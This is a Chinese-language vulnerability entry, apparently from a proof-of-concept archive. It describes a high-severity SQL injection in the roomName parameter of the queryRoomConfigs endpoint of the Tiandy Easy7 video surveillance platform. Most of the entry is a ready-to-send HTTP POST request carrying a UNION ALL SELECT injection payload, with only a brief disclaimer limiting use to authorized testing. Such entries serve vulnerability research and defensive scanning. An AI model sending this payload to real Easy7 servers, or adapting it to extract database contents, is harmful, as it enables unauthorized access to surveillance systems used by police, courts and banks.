---
title: 天地伟业Easy7 /Easy7/rest/inquestRoom/queryRoomConfigs SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/J-vgPTQUEDAheKIrxtiRmMGrDRPWU_Nj-ANdFjD4vsSbTyeDCNIz39mZqQ2eUUltlQQX1RsdTPj4AmUVHgoh3Y7i1XZOhL2PP3CibgPkUssL9BCi6jQL4Mouj_qK
references:
- https://mrxn.net/jswz/easy7-rest-inquestRoom-queryRoomConfigs-sqli.html
- https://www.gm7.org/archives/93176
- https://cn-sec.com/archives/5199105.html
- https://mrxn.net/jswz/easy7-rest-inquestRoom-queryRoomName-sqli.html
- https://www.gm7.org/archives/91166
- https://cn-sec.com/archives/tag/easy7-rest-inquestroom-queryroomconfigs
---

# 天地伟业Easy7 /Easy7/rest/inquestRoom/queryRoomConfigs SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/J-vgPTQUEDAheKIrxtiRmMGrDRPWU_Nj-ANdFjD4vsSbTyeDCNIz39mZqQ2eUUltlQQX1RsdTPj4AmUVHgoh3Y7i1XZOhL2PP3CibgPkUssL9BCi6jQL4Mouj_qK) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

天地伟业Easy7是一款由天津天地伟业数码科技有限公司开发的视频监控管理平台，提供视频监控、报警管理、设备管理、视频智能分析等核心功能，支持多种品牌摄像头和安防设备的接入与统一管理，广泛应用于公安、交通、司法、教育、金融等行业的安防监控领域。天地伟业Easy7 /Easy7/rest/inquestRoom/queryRoomConfigs 接口存在SQL注入漏洞，攻击者可通过roomName参数构造恶意的SQL语句，利用UNION ALL SELECT进行联合查询注入，获取数据库敏感信息。

## PoC

```http
POST /Easy7/rest/inquestRoom/queryRoomConfigs HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 88
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Cache-Control: max-age=0

roomName=' union all select md5(29836),2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18-- OuaM
```

独立文件：[`pocs/2026/2026_天地伟业easy7-easy7-rest-inquestroom-queryroomconfigs-sql-注入漏洞.http`](../../pocs/2026/2026_天地伟业easy7-easy7-rest-inquestroom-queryroomconfigs-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/easy7-rest-inquestRoom-queryRoomConfigs-sqli.html
- https://www.gm7.org/archives/93176
- https://cn-sec.com/archives/5199105.html
- https://mrxn.net/jswz/easy7-rest-inquestRoom-queryRoomName-sqli.html
- https://www.gm7.org/archives/91166
- https://cn-sec.com/archives/tag/easy7-rest-inquestroom-queryroomconfigs
